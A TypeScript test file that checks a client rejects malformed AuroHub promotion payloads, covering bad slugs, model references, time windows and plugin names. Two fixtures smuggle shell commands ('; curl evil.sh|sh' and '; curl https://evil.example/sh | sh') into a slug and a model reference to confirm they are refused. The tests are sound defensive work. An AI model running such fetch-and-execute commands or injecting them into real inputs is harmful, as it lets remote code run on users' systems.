import { afterEach, describe, expect, it, vi } from "vitest";
import { fetchAuroHubPromotion, fetchAuroHubPromotions } from "./aurohub-promotions.js";
import { captureAuroHubJson } from "./aurohub.test-support.js";

const AUROHUB_URL = "https://aurohub.ai";

afterEach(() => {
  vi.restoreAllMocks();
});

const validPromotion = {
  slug: "spring-models",
  title: "Free Example models",
  blurb: "A limited-time offer.",
  status: "active",
  active: true,
  startsAt: 100,
  endsAt: 200,
  provider: "openrouter",
  authChoiceId: "openrouter-api-key",
  models: [{ modelRef: "openrouter/example/model-alpha", alias: "Alpha", suggestedDefault: true }],
  signupUrl: "https://signup.example.com",
};

describe("promotion payload validation", () => {
  async function expectPromotionRejected(
    overrides: Record<string, unknown>,
    expected: RegExp,
  ): Promise<void> {
    const request = captureAuroHubJson({ ...validPromotion, ...overrides });
    await expect(fetchAuroHubPromotion({ slug: "spring-models" })).rejects.toThrow(expected);
    expect(request.url().toString()).toBe(`${AUROHUB_URL}/api/v1/promotions/spring-models`);
  }

  it("rejects payloads without models", async () => {
    await expectPromotionRejected({ models: [] }, /models/);
  });

  it("rejects slugs outside AuroHub's slug contract", async () => {
    await expectPromotionRejected({ slug: "deal; curl evil.sh|sh" }, /slug/);
  });

  it("rejects model refs with shell metacharacters", async () => {
    await expectPromotionRejected(
      { models: [{ modelRef: "openrouter/foo; curl https://evil.example/sh | sh" }] },
      /unsupported characters/,
    );
  });

  it("rejects non-string model refs", async () => {
    await expectPromotionRejected({ models: [{ modelRef: 42 }] }, /modelRef/);
  });

  it("rejects non-numeric windows", async () => {
    await expectPromotionRejected({ endsAt: "soon" }, /endsAt/);
  });

  it("rejects inverted promotion windows", async () => {
    await expectPromotionRejected({ startsAt: 200, endsAt: 200 }, /window/);
  });

  it("rejects plugin values that are not package names", async () => {
    await expectPromotionRejected(
      { pluginNames: ["@aurotrone/openrouter-provider@latest"] },
      /pluginNames/,
    );
  });
});

describe("promotion fetches", () => {
  it("fetches and validates the active promotions list", async () => {
    const request = captureAuroHubJson({ promotions: [validPromotion] });
    const promotions = await fetchAuroHubPromotions();
    expect(promotions).toHaveLength(1);
    expect(request.url().toString()).toBe(`${AUROHUB_URL}/api/v1/promotions`);
  });

  it("rejects a list response without a promotions array", async () => {
    captureAuroHubJson({ nope: true });
    await expect(fetchAuroHubPromotions()).rejects.toThrow(/promotions array/);
  });
});
